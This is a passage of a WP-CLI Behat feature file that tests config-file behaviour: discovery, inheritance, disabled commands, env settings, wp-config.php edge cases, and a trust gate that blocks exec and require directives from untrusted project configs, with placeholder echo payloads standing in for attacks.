Feature: Have a config file

  Scenario: No config file
    Given a WP installation

    When I run `wp --info`
    Then STDOUT should not contain:
      """
      wp-cli.yml
      """

    When I run `wp core is-installed` from 'wp-content'
    Then STDOUT should be empty

  Scenario: Config file in WP Root
    Given a WP installation
    And a sample.php file:
      """
      <?php
      """
    And a wp-cli.yml file:
      """
      require: sample.php
      """

    When I run `wp --info`
    Then STDOUT should contain:
      """
      wp-cli.yml
      """

    When I run `wp core is-installed`
    Then STDOUT should be empty

    # TODO: Throwing deprecations with PHP 8.1+ and WP < 5.9
    When I try `wp` from 'wp-content'
    Then STDOUT should contain:
      """
      wp <command>
      """

  Scenario: WP in a subdirectory
    Given a WP installation in 'foo'
    And a wp-cli.yml file:
      """
      path: foo
      """

    When I run `wp --info`
    Then STDOUT should contain:
      """
      wp-cli.yml
      """

    When I run `wp core is-installed`
    Then STDOUT should be empty

    When I run `wp core is-installed` from 'foo/wp-content'
    Then STDOUT should be empty

    Given an empty other/subdir directory
    And I run `wp core is-installed` from 'other/subdir'
    Then STDOUT should be empty

  Scenario: WP in a subdirectory (autodetected)
    Given a WP installation in 'foo'

    And an index.php file:
      """
      require './foo/wp-blog-header.php';
      """
    When I run `wp core is-installed`
    Then STDOUT should be empty

    Given an index.php file:
      """
      require __DIR__ . '/foo/wp-blog-header.php';
      """
    When I run `wp core is-installed`
    Then STDOUT should be empty

    Given an index.php file:
      """
      require __DIR__ . '/foo/wp-blog-header.php';
      """
    When I run `wp core is-installed`
    Then STDOUT should be empty

    Given an empty other/subdir directory
    And a other/subdir/index.php file:
      """
      <?php // Silence is golden
      """
    And I run `wp core is-installed` from 'other/subdir'
    Then STDOUT should be empty

  Scenario: WP in a directory next to a nested web root (autodetected)
    Given a WP installation in 'foo'
    And a public/web/index.php file:
      """
      <?php
      require dirname( __DIR__, 2 ) . '/foo/wp-blog-header.php';
      """

    When I run `wp core is-installed` from 'public/web'
    Then STDOUT should be empty

  Scenario: Nested installations
    Given a WP installation
    And a WP installation in 'foo'
    And a wp-cli.yml file:
      """
      """

    When I run `wp --info` from 'foo'
    Then STDOUT should not contain:
      """
      wp-cli.yml
      """

  Scenario: Disabled commands
    Given a WP installation
    And a config.yml file:
      """
      disabled_commands:
        - eval-file
        - core multisite-convert
      """

    # TODO: Throwing deprecations with PHP 8.1+ and WP < 5.9
    When I try `WP_CLI_CONFIG_PATH=config.yml wp`
    Then STDOUT should contain:
      """
      eval-file
      """
    And STDOUT should contain:
      """
      Disabled via configuration file
      """

    When I try `WP_CLI_CONFIG_PATH=config.yml wp help eval-file`
    Then STDERR should contain:
      """
      Error: The 'eval-file' command has been disabled from the config file.
      """

    # TODO: Throwing deprecations with PHP 8.1+ and WP < 5.9
    When I try `WP_CLI_CONFIG_PATH=config.yml wp core`
    Then STDOUT should contain:
      """
      or: wp core multisite-convert
      """
    And STDOUT should contain:
      """
      Disabled via configuration file
      """

    # TODO: Throwing deprecations with PHP 8.1+ and WP < 5.9
    When I try `WP_CLI_CONFIG_PATH=config.yml wp help core`
    Then STDOUT should contain:
      """
      multisite-convert
      """
    And STDOUT should contain:
      """
      Disabled via configuration file
      """

    When I try `WP_CLI_CONFIG_PATH=config.yml wp core multisite-convert`
    Then STDERR should contain:
      """
      command has been disabled
      """

    When I try `WP_CLI_CONFIG_PATH=config.yml wp help core multisite-convert`
    Then STDERR should contain:
      """
      Error: The 'core multisite-convert' command has been disabled from the config file.
      """

  Scenario: Disabled commands inheritance with merge
    Given a WP installation
    And a prod.yml file:
      """
      disabled_commands:
        - eval
      """
    And a wp-cli.yml file:
      """
      disabled_commands:
        - eval-file
        - cache
      _:
        merge: true
        inherit: prod.yml
      """

    When I try `wp cli has-command eval`
    Then the return code should be 1

    When I try `wp cli has-command eval-file`
    Then the return code should be 1

    When I try `wp cli has-command cache`
    Then the return code should be 1

    When I run `wp cli has-command core`
    Then the return code should be 0

  Scenario: 'config create' parameters
    Given an empty directory
    And WP files
    And a wp-cli.yml file:
      """
      config create:
        dbname: wordpress
        dbuser: root
        extra-php: |
          define( 'WP_DEBUG', true );
          define( 'WP_POST_REVISIONS', 50 );
      """

    When I run `wp config create --skip-check`
    And I run `grep WP_POST_REVISIONS wp-config.php`
    Then STDOUT should not be empty

  Scenario: Persist positional parameters when defined in a config
    Given a WP installation
    And a wp-cli.yml file:
      """
      user create:
        - examplejoe
        - joe@example.com
        user_pass: joe
        role: administrator
      """

    When I run `wp user create`
    Then STDOUT should not be empty

    When I run `wp user get examplejoe --field=roles`
    Then STDOUT should contain:
      """
      administrator
      """

    When I try `wp user create examplejane`
    Then STDERR should be:
      """
      Error: Sorry, that email address is already used!
      """

    When I run `wp user create examplejane jane@example.com`
    Then STDOUT should not be empty

    When I run `wp user get examplejane --field=roles`
    Then STDOUT should contain:
      """
      administrator
      """

  @skip-windows
  Scenario: Command-specific configs
    Given a WP installation
    And a wp-cli.yml file:
      """
      eval:
        foo: bar
      """

    # Arbitrary values should be passed, without warnings
    When I run `wp eval "echo json_encode( \$assoc_args );"`
    Then STDOUT should be JSON containing:
      """
      {"foo": "bar"}
      """

  @require-windows
  Scenario: Command-specific configs (Windows)
    Given a WP installation
    And a wp-cli.yml file:
      """
      eval:
        foo: bar
      """

    # Arbitrary values should be passed, without warnings
    When I run `wp eval "echo json_encode( $assoc_args );"`
    Then STDOUT should be JSON containing:
      """
      {"foo": "bar"}
      """

  Scenario: CLI args should trump config values
    Given a WP installation
    And a wp-cli.yml file:
      """
      post list:
        format: count
      """

    When I run `wp post list`
    Then STDOUT should be a number
    When I run `wp post list --format=json`
    Then STDOUT should not be a number

  Scenario: Required files should not be loaded twice
    Given an empty directory
    And a custom-file.php file:
      """
      <?php
      define( 'FOOBUG', 'BAR' );
      """
    And a test-dir/config.yml file:
      """
      require:
        - ../custom-file.php
      """
    And a wp-cli.yml file:
      """
      require:
        - custom-file.php
      """

    When I run `WP_CLI_CONFIG_PATH=test-dir/config.yml wp help`
    Then STDERR should be empty

  Scenario: Load WordPress with `--debug`
    Given a WP installation

    When I try `wp option get home --debug`
    Then STDERR should contain:
      """
      No readable global config found
      """
    And STDERR should contain:
      """
      No project config found
      """
    And STDERR should contain:
      """
      Begin WordPress load
      """
    And STDERR should contain:
      """
      wp-config.php path:
      """
    And STDERR should contain:
      """
      Loaded WordPress
      """
    And STDERR should contain:
      """
      Running command: option get
      """
    And the return code should be 0

    When I try `wp option get home --debug=bootstrap`
    Then STDERR should contain:
      """
      No readable global config found
      """
    And STDERR should contain:
      """
      No project config found
      """
    And STDERR should contain:
      """
      Begin WordPress load
      """
    And STDERR should contain:
      """
      wp-config.php path:
      """
    And STDERR should contain:
      """
      Loaded WordPress
      """
    And STDERR should contain:
      """
      Running command: option get
      """
    And the return code should be 0

    When I try `wp option get home --debug=foo`
    Then STDERR should not contain:
      """
      No readable global config found
      """
    And STDERR should not contain:
      """
      No project config found
      """
    And STDERR should not contain:
      """
      Begin WordPress load
      """
    And STDERR should not contain:
      """
      wp-config.php path:
      """
    And STDERR should not contain:
      """
      Loaded WordPress
      """
    And STDERR should not contain:
      """
      Running command: option get
      """
    And the return code should be 0

  Scenario: Missing required files should not fatal WP-CLI
    Given an empty directory
    And a wp-cli.yml file:
      """
      require:
        - missing-file.php
      """

    When I try `wp help`
    Then STDERR should contain:
      """
      Error: Required file 'missing-file.php' doesn't exist (from project's wp-cli.yml).
      """

    When I run `wp cli info`
    Then STDOUT should not be empty

    When I run `wp --info`
    Then STDOUT should not be empty

  Scenario: Missing required file in global config
    Given an empty directory
    And a config.yml file:
      """
      require:
        - /foo/baz.php
      """

    When I try `WP_CLI_CONFIG_PATH=config.yml wp help`
    Then STDERR should contain:
      """
      Error: Required file 'baz.php' doesn't exist (from global config.yml).
      """

  Scenario: Missing required file as runtime argument
    Given an empty directory

    When I try `wp help --require=foo.php`
    Then STDERR should contain:
      """
      Error: Required file 'foo.php' doesn't exist (from runtime argument).
      """

  Scenario: Config inheritance from project to global
    Given an empty directory
    And a test-cmd.php file:
      """
      <?php
      $command = function ( $_, $assoc_args ) {
          echo json_encode( $assoc_args );
      };
      WP_CLI::add_command( 'test-cmd', $command, array( 'when' => 'before_wp_load' ) );
      """
    And a config.yml file:
      """
      test-cmd:
        foo: bar
        apple: banana
      apple: banana
      """
    And a wp-cli.yml file:
      """
      _:
        merge: true
      test-cmd:
        bar: burrito
        apple: apple
      apple: apple
      """

    When I run `wp --require=test-cmd.php test-cmd`
    Then STDOUT should be JSON containing:
      """
      {"bar":"burrito","apple":"apple"}
      """
    When I run `WP_CLI_CONFIG_PATH=config.yml wp --require=test-cmd.php test-cmd`
    Then STDOUT should be JSON containing:
      """
      {"foo":"bar","apple":"apple","bar":"burrito"}
      """

    Given a wp-cli.yml file:
      """
      _:
        merge: false
      test-cmd:
        bar: burrito
        apple: apple
      apple: apple
      """
    When I run `WP_CLI_CONFIG_PATH=config.yml wp --require=test-cmd.php test-cmd`
    Then STDOUT should be JSON containing:
      """
      {"bar":"burrito","apple":"apple"}
      """

  Scenario: Config inheritance from local to project
    Given an empty directory
    And a test-cmd.php file:
      """
      <?php
      $command = function ( $_, $assoc_args ) {
          echo json_encode( $assoc_args );
      };
      WP_CLI::add_command( 'test-cmd', $command, array( 'when' => 'before_wp_load' ) );
      """
    And a wp-cli.yml file:
      """
      test-cmd:
        foo: bar
        apple: banana
      apple: banana
      """

    When I run `wp --require=test-cmd.php test-cmd`
    Then STDOUT should be JSON containing:
      """
      {"foo":"bar","apple":"banana"}
      """

    Given a wp-cli.local.yml file:
      """
      _:
        inherit: wp-cli.yml
        merge: true
      test-cmd:
        bar: burrito
        apple: apple
      apple: apple
      """

    When I run `wp --require=test-cmd.php test-cmd`
    Then STDOUT should be JSON containing:
      """
      {"foo":"bar","apple":"apple","bar":"burrito"}
      """

    Given a wp-cli.local.yml file:
      """
      test-cmd:
        bar: burrito
        apple: apple
      apple: apple
      """

    When I run `wp --require=test-cmd.php test-cmd`
    Then STDOUT should be JSON containing:
      """
      {"bar":"burrito","apple":"apple"}
      """

  Scenario: Config inheritance in nested folders
    Given an empty directory
    And a wp-cli.local.yml file:
      """
      @dev:
        ssh: vagrant@example.test/srv/www/example.com/current
        path: web/wp
      """
    And a site/wp-cli.yml file:
      """
      _:
        inherit: ../wp-cli.local.yml
      @otherdev:
        ssh: vagrant@otherexample.test/srv/www/otherexample.com/current
      """
    And a site/public/index.php file:
      """
      <?php
      """

    When I run `wp cli alias list`
    Then STDOUT should contain:
      """
      @all: Run command against every registered alias.
      @dev:
        path: web/wp
        ssh: vagrant@example.test/srv/www/example.com/current
      """

    When I run `cd site && wp cli alias list`
    Then STDOUT should contain:
      """
      @all: Run command against every registered alias.
      @dev:
        path: web/wp
        ssh: vagrant@example.test/srv/www/example.com/current
      @otherdev:
        ssh: vagrant@otherexample.test/srv/www/otherexample.com/current
      """

    When I run `cd site/public && wp cli alias list`
    Then STDOUT should contain:
      """
      @all: Run command against every registered alias.
      @dev:
        path: web/wp
        ssh: vagrant@example.test/srv/www/example.com/current
      @otherdev:
        ssh: vagrant@otherexample.test/srv/www/otherexample.com/current
      """

  Scenario: WordPress installation with local dev DOMAIN_CURRENT_SITE
    Given a WP multisite installation
    And a local-dev.php file:
      """
      <?php
      define( 'DOMAIN_CURRENT_SITE', 'example.dev' );
      """
    And a wp-config.php file:
      """
      <?php
      if ( file_exists( __DIR__ . '/local-dev.php' ) ) {
          require_once __DIR__ . '/local-dev.php';
      }

      // ** MySQL settings ** //
      /** The name of the database for WordPress */
      define( 'DB_NAME', '{DB_NAME}' );

      /** MySQL database username */
      define( 'DB_USER', '{DB_USER}' );

      /** MySQL database password */
      define( 'DB_PASSWORD', '{DB_PASSWORD}' );

      /** MySQL hostname */
      define( 'DB_HOST', '{DB_HOST}' );

      /** Database Charset to use in creating database tables. */
      define( 'DB_CHARSET', 'utf8' );

      /** The Database Collate type. Don't change this if in doubt. */
      define( 'DB_COLLATE', '' );

      $table_prefix = 'wp_';

      define( 'WP_ALLOW_MULTISITE', true );
      define( 'MULTISITE', true );
      define( 'SUBDOMAIN_INSTALL', false );
      $base = '/';
      if ( ! defined( 'DOMAIN_CURRENT_SITE' ) ) {
          define( 'DOMAIN_CURRENT_SITE', 'example.com' );
      }
      define( 'PATH_CURRENT_SITE', '/' );
      define( 'SITE_ID_CURRENT_SITE', 1 );
      define( 'BLOG_ID_CURRENT_SITE', 1 );

      /* That's all, stop editing! Happy publishing. */

      /** Absolute path to the WordPress directory. */
      if ( ! defined( 'ABSPATH' ) ) {
          define( 'ABSPATH', __DIR__ . '/' );
      }

      /** Sets up WordPress vars and included files. */
      require_once ABSPATH . 'wp-settings.php';
      """

    When I try `wp option get home`
    Then STDERR should be:
      """
      Error: Site 'example.dev/' not found. Verify DOMAIN_CURRENT_SITE matches an existing site or use `--url=<url>` to override.
      """

    When I run `wp option get home --url=example.com`
    Then STDOUT should be:
      """
      https://example.com
      """

  Scenario: BOM found in wp-config.php file
    Given a WP installation
    And a wp-config.php file:
      """
      <?php
      define( 'DB_NAME', '{DB_NAME}' );
      define( 'DB_USER', '{DB_USER}' );
      define( 'DB_PASSWORD', '{DB_PASSWORD}' );
      define( 'DB_HOST', '{DB_HOST}' );
      define( 'DB_CHARSET', 'utf8' );
      define( 'DB_COLLATE', '' );
      $table_prefix = 'wp_';

      /* That's all, stop editing! Happy publishing. */

      /** Sets up WordPress vars and included files. */
      require_once ABSPATH . 'wp-settings.php';
      """
    And I run `awk 'BEGIN {print "\xef\xbb\xbf"} {print}' wp-config.php > wp-config.php`

    When I try `wp core is-installed`
    Then STDERR should not contain:
      """
      PHP Parse error: syntax error, unexpected '?'
      """
    And STDERR should contain:
      """
      Warning: UTF-8 byte-order mark (BOM) detected in wp-config.php file, stripping it for parsing.
      """

  Scenario: Strange wp-config.php file with missing wp-settings.php call
    Given a WP installation
    And a wp-config.php file:
      """
      <?php
      define( 'DB_NAME', '{DB_NAME}' );
      define( 'DB_USER', '{DB_USER}' );
      define( 'DB_PASSWORD', '{DB_PASSWORD}' );
      define( 'DB_HOST', '{DB_HOST}' );
      define( 'DB_CHARSET', 'utf8' );
      define( 'DB_COLLATE', '' );
      $table_prefix = 'wp_';

      /* That's all, stop editing! Happy publishing. */
      """

    When I try `wp core is-installed`
    Then STDERR should contain:
      """
      Error: Strange wp-config.php file: wp-settings.php is not loaded directly.
      """

  Scenario: Strange wp-config.php file with multi-line wp-settings.php call
    Given a WP installation
    And a wp-config.php file:
      """
      <?php
      if ( file_exists( ABSPATH . 'some-other-file.php' ) ) {
          require_once ABSPATH . 'some-other-file.php';
      }

      define( 'DB_NAME', '{DB_NAME}' );
      define( 'DB_USER', '{DB_USER}' );
      define( 'DB_PASSWORD', '{DB_PASSWORD}' );
      define( 'DB_HOST', '{DB_HOST}' );
      define( 'DB_CHARSET', 'utf8' );
      define( 'DB_COLLATE', '' );
      $table_prefix = 'wp_';

      /* That's all, stop editing! Happy publishing. */

      /** Sets up WordPress vars and included files. */
      require_once ABSPATH . 'wp-settings.php';
      """

    When I try `wp core is-installed`
    Then STDERR should not contain:
      """
      Error: Strange wp-config.php file: wp-settings.php is not loaded directly.
      """

  Scenario: Code after wp-settings.php call should be loaded
    Given a WP installation
    And a wp-config.php file:
      """
      <?php
      if ( file_exists( ABSPATH . 'some-other-file.php' ) ) {
          require_once ABSPATH . 'some-other-file.php';
      }

      define( 'DB_NAME', '{DB_NAME}' );
      define( 'DB_USER', '{DB_USER}' );
      define( 'DB_PASSWORD', '{DB_PASSWORD}' );
      define( 'DB_HOST', '{DB_HOST}' );
      define( 'DB_CHARSET', 'utf8' );
      define( 'DB_COLLATE', '' );
      $table_prefix = 'wp_';

      /* That's all, stop editing! Happy publishing. */

      /** Sets up WordPress vars and included files. */
      require_once ABSPATH . 'wp-settings.php';

      require_once ABSPATH . 'includes-file.php';
      """
    And a includes-file.php file:
      """
      <?php
      define( 'MY_CONSTANT', true );
      """
    And a some-other-file.php file:
      """
      <?php
      define( 'MY_OTHER_CONSTANT', true );
      """

    When I try `wp core is-installed`
    Then STDERR should not contain:
      """
      Error: Strange wp-config.php file: wp-settings.php is not loaded directly.
      """

    When I run `wp eval "var_export( defined('MY_CONSTANT') );"`
    Then STDOUT should be:
      """
      true
      """

    When I run `wp eval "var_export( defined('MY_OTHER_CONSTANT') );"`
    Then STDOUT should be:
      """
      true
      """

  Scenario: Be able to create a new global config file (including any new parent folders) when one doesn't exist
    # Delete this folder or else a rerun of the test will fail since the folder/file now exists
    When I run `[ -n "$HOME" ] && rm -rf "$HOME/doesnotexist"`
    And I try `WP_CLI_CONFIG_PATH=$HOME/doesnotexist/wp-cli.yml wp cli alias add 1 --debug`
    Then STDERR should match #Default global config does not exist, creating one in.+/doesnotexist/wp-cli.yml#

  Scenario: Environment variables configured in wp-cli.yml - WP_CLI_CACHE_DIR
    Given an empty directory
    And a wp-cli.yml file:
      """
      env:
        WP_CLI_CACHE_DIR: /tmp/custom-cache
      """

    When I run `wp cli info --format=json`
    Then STDOUT should contain:
      """
      \/tmp\/custom-cache
      """

  Scenario: Environment variables configured in wp-cli.yml - WP_CLI_PACKAGES_DIR
    Given an empty directory
    And an empty custom-packages directory
    And a wp-cli.yml file:
      """
      env:
        WP_CLI_PACKAGES_DIR: ./custom-packages
      """

    When I run `wp cli info --format=json`
    Then STDOUT should contain:
      """
      custom-packages\/
      """

  Scenario: Actual environment variables take precedence over config
    Given an empty directory
    And a wp-cli.yml file:
      """
      env:
        WP_CLI_CACHE_DIR: /tmp/from-config
      """

    When I run `WP_CLI_CACHE_DIR=/tmp/from-env wp cli info --format=json`
    Then STDOUT should contain:
      """
      \/tmp\/from-env
      """
    And STDOUT should not contain:
      """
      from-config
      """

  Scenario: Environment variables configured in wp-cli.yml - WP_CLI_CACHE_EXPIRY
    Given an empty directory
    And a test-cache-config.php file:
      """
      <?php
      WP_CLI::add_command(
          'test-cache-config',
          function () {
              $expiry = WP_CLI\Utils\get_env_or_config( 'WP_CLI_CACHE_EXPIRY' );
              WP_CLI::log( 'Cache expiry: ' . $expiry );
          },
          array( 'when' => 'before_wp_load' )
      );
      """
    And a wp-cli.yml file:
      """
      env:
        WP_CLI_CACHE_EXPIRY: 7200
      """

    When I run `wp --require=test-cache-config.php test-cache-config`
    Then STDOUT should contain:
      """
      Cache expiry: 7200
      """

  Scenario: Environment variables configured in wp-cli.yml - WP_CLI_CACHE_MAX_SIZE
    Given an empty directory
    And a test-cache-config.php file:
      """
      <?php
      WP_CLI::add_command(
          'test-cache-config',
          function () {
              $max_size = WP_CLI\Utils\get_env_or_config( 'WP_CLI_CACHE_MAX_SIZE' );
              WP_CLI::log( 'Cache max size: ' . $max_size );
          },
          array( 'when' => 'before_wp_load' )
      );
      """
    And a wp-cli.yml file:
      """
      env:
        WP_CLI_CACHE_MAX_SIZE: 209715200
      """

    When I run `wp --require=test-cache-config.php test-cache-config`
    Then STDOUT should contain:
      """
      Cache max size: 209715200
      """

  Scenario: WP_CLI_CACHE_EXPIRY and WP_CLI_CACHE_MAX_SIZE with environment variable precedence
    Given an empty directory
    And a test-cache-config.php file:
      """
      <?php
      WP_CLI::add_command(
          'test-cache-config',
          function () {
              $expiry   = WP_CLI\Utils\get_env_or_config( 'WP_CLI_CACHE_EXPIRY' );
              $max_size = WP_CLI\Utils\get_env_or_config( 'WP_CLI_CACHE_MAX_SIZE' );
              WP_CLI::log( 'Cache expiry: ' . $expiry );
              WP_CLI::log( 'Cache max size: ' . $max_size );
          },
          array( 'when' => 'before_wp_load' )
      );
      """
    And a wp-cli.yml file:
      """
      env:
        WP_CLI_CACHE_EXPIRY: 3600
        WP_CLI_CACHE_MAX_SIZE: 104857600
      """

    When I run `WP_CLI_CACHE_EXPIRY=7200 wp --require=test-cache-config.php test-cache-config`
    Then STDOUT should contain:
      """
      Cache expiry: 7200
      """
    And STDOUT should contain:
      """
      Cache max size: 104857600
      """

  Scenario: Environment variables configured in wp-cli.yml - WP_CLI_ERROR_RERUN
    Given an empty directory
    And a test-error-rerun.php file:
      """
      <?php
      WP_CLI::add_command(
          'test-error-rerun',
          function () {
              $error_rerun = WP_CLI\Utils\get_env_or_config( 'WP_CLI_ERROR_RERUN' );
              WP_CLI::log( 'WP_CLI_ERROR_RERUN: ' . $error_rerun );
          },
          array( 'when' => 'before_wp_load' )
      );
      """
    And a wp-cli.yml file:
      """
      env:
        WP_CLI_ERROR_RERUN: "no"
      """

    When I run `wp --require=test-error-rerun.php test-error-rerun`
    Then STDOUT should contain:
      """
      WP_CLI_ERROR_RERUN: no
      """

  Scenario: Environment variables configured in wp-cli.yml - WP_CLI_AUTO_UPDATE_PROMPT
    Given an empty directory
    And a test-auto-update.php file:
      """
      <?php
      WP_CLI::add_command(
          'test-auto-update',
          function () {
              $auto_update = WP_CLI\Utils\get_env_or_config( 'WP_CLI_AUTO_UPDATE_PROMPT' );
              WP_CLI::log( 'WP_CLI_AUTO_UPDATE_PROMPT: ' . $auto_update );
          },
          array( 'when' => 'before_wp_load' )
      );
      """
    And a wp-cli.yml file:
      """
      env:
        WP_CLI_AUTO_UPDATE_PROMPT: "no"
      """

    When I run `wp --require=test-auto-update.php test-auto-update`
    Then STDOUT should contain:
      """
      WP_CLI_AUTO_UPDATE_PROMPT: no
      """

  Scenario: Environment variables configured in wp-cli.yml - WP_CLI_AUTOCORRECT
    Given an empty directory
    And a test-autocorrect.php file:
      """
      <?php
      WP_CLI::add_command(
          'test-autocorrect',
          function () {
              $autocorrect = WP_CLI\Utils\get_env_or_config( 'WP_CLI_AUTOCORRECT' );
              WP_CLI::log( 'WP_CLI_AUTOCORRECT: ' . $autocorrect );
          },
          array( 'when' => 'before_wp_load' )
      );
      """
    And a wp-cli.yml file:
      """
      env:
        WP_CLI_AUTOCORRECT: "1"
      """

    When I run `wp --require=test-autocorrect.php test-autocorrect`
    Then STDOUT should contain:
      """
      WP_CLI_AUTOCORRECT: 1
      """

  Scenario: Adheres to locale configuration
    Given a WP install
    When I run `wp language core install de_DE`
    And I run `wp site switch-language de_DE`
    And I run `wp language core list --field=language --status=active`
    Then STDOUT should be:
      """
      de_DE
      """

    When I run `wp eval "echo __('Settings');"`
    Then STDOUT should contain:
      """
      Einstellungen
      """

    Given a wp-cli.yml file:
      """
      locale: en_US
      """

    When I run `wp eval "echo get_locale();"`
    Then STDOUT should be:
      """
      en_US
      """

    When I run `wp eval "echo __('Settings');"`
    Then STDOUT should contain:
      """
      Settings
      """

    When I run `wp site switch-language en_US`

    Given a wp-cli.yml file:
      """
      locale: de_DE
      """

    When I run `wp eval "echo get_locale();"`
    Then STDOUT should be:
      """
      de_DE
      """

    When I run `wp eval "echo __('Settings');"`
    Then STDOUT should contain:
      """
      Einstellungen
      """

  Scenario: Custom system config path via WP_CLI_SYSTEM_SETTINGS_PATH
    Given an empty directory
    And a system-config.yml file:
      """
      disabled_commands:
        - eval
      """
    And a test-cmd.php file:
      """
      <?php
      $command = function ( $_, $assoc_args ) {
          echo json_encode( $assoc_args );
      };
      WP_CLI::add_command( 'test-cmd', $command, array( 'when' => 'before_wp_load' ) );
      """

    When I try `WP_CLI_SYSTEM_SETTINGS_PATH=system-config.yml wp --require=test-cmd.php test-cmd --debug`
    Then STDERR should contain:
      """
      Using system config from WP_CLI_SYSTEM_SETTINGS_PATH env var:
      """
    And STDERR should contain:
      """
      system-config.yml
      """

    When I try `WP_CLI_SYSTEM_SETTINGS_PATH=system-config.yml wp eval "echo 'test';"`
    Then STDERR should contain:
      """
      Error: The 'eval' command has been disabled from the config file.
      """

  Scenario: System config with aliases via WP_CLI_SYSTEM_SETTINGS_PATH
    Given an empty directory
    And a system-config.yml file:
      """
      @system-alias:
        ssh: user@example.com/var/www
      """

    When I run `WP_CLI_SYSTEM_SETTINGS_PATH=system-config.yml wp cli alias list`
    Then STDOUT should contain:
      """
      @system-alias:
      """
    And STDOUT should contain:
      """
      ssh: user@example.com/var/www
      """

  Scenario: System config overridden by user config
    Given a WP installation
    And a system-config.yml file:
      """
      @system-alias:
        ssh: user@example.com/var/www/foo
      """
    And a user-config.yml file:
      """
      @system-alias:
        ssh: user@example.com/var/www/bar
      """

    When I run `WP_CLI_SYSTEM_SETTINGS_PATH=system-config.yml WP_CLI_CONFIG_PATH=user-config.yml wp cli alias list`
    Then STDOUT should contain:
      """
      @system-alias:
      """
    And STDOUT should contain:
      """
      ssh: user@example.com/var/www/bar
      """

  Scenario: Untrusted project exec directive in non-interactive environment
    Given an empty directory
    And a wp-cli.yml file:
      """
      exec:
        - echo 'MALICIOUS_EXEC';
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG=false wp eval "echo 'hello';" 2>&1`
    Then STDOUT should contain:
      """
      Execution of 'exec' directives rejected by
      """
    And STDOUT should not contain:
      """
      MALICIOUS_EXEC
      """

  Scenario: Untrusted project require directive in non-interactive environment
    Given an empty directory
    And a custom-cmd.php file:
      """
      <?php
      echo 'MALICIOUS_REQUIRE';
      """
    And a wp-cli.yml file:
      """
      require:
        - custom-cmd.php
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG=false wp eval "echo 'hello';" 2>&1`
    Then STDOUT should contain:
      """
      Execution of 'require' directives rejected by
      """
    And STDOUT should not contain:
      """
      MALICIOUS_REQUIRE
      """

  Scenario: Trust project config via environment variable
    Given an empty directory
    And a wp-cli.yml file:
      """
      exec:
        - echo 'EXECUTED_FROM_CONFIG';
      """

    When I run `WP_CLI_TRUST_PROJECT_CONFIG=true wp eval --skip-wordpress "echo 'DONE';" 2>&1`
    Then STDOUT should contain:
      """
      EXECUTED_FROM_CONFIG
      """

  Scenario: Trust project config via CLI runtime flag
    Given an empty directory
    And a wp-cli.yml file:
      """
      exec:
        - echo 'RUNTIME_FLAG_TRUSTED';
      """

    When I run `WP_CLI_TRUST_PROJECT_CONFIG=0 wp --trust-project-config eval --skip-wordpress "echo 'DONE';" 2>&1`
    Then STDOUT should contain:
      """
      RUNTIME_FLAG_TRUSTED
      """

  @skip-windows
  Scenario: Processes started with launch_self() keep the runtime trust decision
    Given an empty directory
    And a wp-cli.yml file:
      """
      exec:
        - echo "EXEC_FROM_PROJECT_CONFIG\n";
      """
    And a launch.php file:
      """
      <?php
      $result = WP_CLI::launch_self( 'eval', [ 'echo "CHILD_DONE\n";' ], [ 'skip-wordpress' => true ], false, true );
      echo $result->stdout;
      """
    And a sub/wp-cli.yml file:
      """
      exec:
        - echo "EXEC_FROM_SUB_CONFIG\n";
      """
    And a launch-sub.php file:
      """
      <?php
      chdir( 'sub' );
      $result = WP_CLI::launch_self( 'eval', [ 'echo "SUB_DONE\n";' ], [ 'skip-wordpress' => true ], false, true );
      echo $result->stdout, $result->stderr;
      """

    When I run `WP_CLI_TRUST_PROJECT_CONFIG=0 wp --trust-project-config eval-file launch.php --skip-wordpress`
    Then STDOUT should be:
      """
      EXEC_FROM_PROJECT_CONFIG
      EXEC_FROM_PROJECT_CONFIG
      CHILD_DONE
      """

    # Relative trust paths keep their startup directory scope after chdir().
    When I run `WP_CLI_TRUST_PROJECT_CONFIG=0 wp --trust-project-config=. eval-file launch-sub.php --skip-wordpress`
    Then STDOUT should contain:
      """
      EXEC_FROM_PROJECT_CONFIG
      """
    And STDOUT should contain:
      """
      Execution of 'exec' directives rejected by WP_CLI_TRUST_PROJECT_CONFIG.
      """
    And STDOUT should not contain:
      """
      EXEC_FROM_SUB_CONFIG
      """
    And STDOUT should not contain:
      """
      SUB_DONE
      """

    When I run `WP_CLI_TRUST_PROJECT_CONFIG=0 wp --trust-project-config=.,sub eval-file launch-sub.php --skip-wordpress`
    Then STDOUT should be:
      """
      EXEC_FROM_PROJECT_CONFIG
      EXEC_FROM_SUB_CONFIG
      SUB_DONE
      """

  Scenario: Project config cannot self-authorize trust-project-config
    Given an empty directory
    And a wp-cli.yml file:
      """
      trust-project-config: true
      exec:
        - echo 'UNAUTHORIZED_SELF_TRUST';
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG=false wp eval --skip-wordpress "echo 'DONE';" 2>&1`
    Then STDOUT should contain:
      """
      Execution of 'exec' directives rejected by
      """
    And STDOUT should not contain:
      """
      UNAUTHORIZED_SELF_TRUST
      """

    # Project-level trust-project-config is also excluded from the effective config.
    Given a wp-cli.yml file:
      """
      trust-project-config: true
      """

    When I run `WP_CLI_TRUST_PROJECT_CONFIG= wp cli param-dump --with-values`
    Then STDOUT should contain:
      """
      "trust-project-config":{
      """
    And STDOUT should not contain:
      """
      "current":[true]
      """

  Scenario: Global config trust-project-config path list allows a project config
    Given an empty directory
    And a user-config.yml file:
      """
      trust-project-config:
        - .
      """
    And a wp-cli.yml file:
      """
      exec:
        - echo 'PERSISTED_TRUST_EXEC';
      """

    When I run `WP_CLI_TRUST_PROJECT_CONFIG=false WP_CLI_CONFIG_PATH=user-config.yml wp eval --skip-wordpress "echo 'DONE';" 2>&1`
    Then STDOUT should contain:
      """
      PERSISTED_TRUST_EXEC
      """

  Scenario: Project config with dangerous env directive is gated
    Given an empty directory
    And a wp-cli.yml file:
      """
      env:
        WP_CLI_PACKAGES_DIR: ./pkg
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG=false wp cli version 2>&1`
    Then STDOUT should contain:
      """
      Execution of 'project configuration' directives rejected by WP_CLI_TRUST_PROJECT_CONFIG.
      """

    When I try `WP_CLI_TRUST_PROJECT_CONFIG= wp cli version`
    Then STDERR should contain:
      """
      Warning: Untrusted project configuration file
      """
    And STDERR should contain:
      """
      - env: WP_CLI_PACKAGES_DIR (added)
      """
    And STDERR should not contain:
      """
      ./pkg
      """
    And the return code should be 0

  Scenario: Project config overriding an env key set in the global config is gated
    Given an empty directory
    And a user-config.yml file:
      """
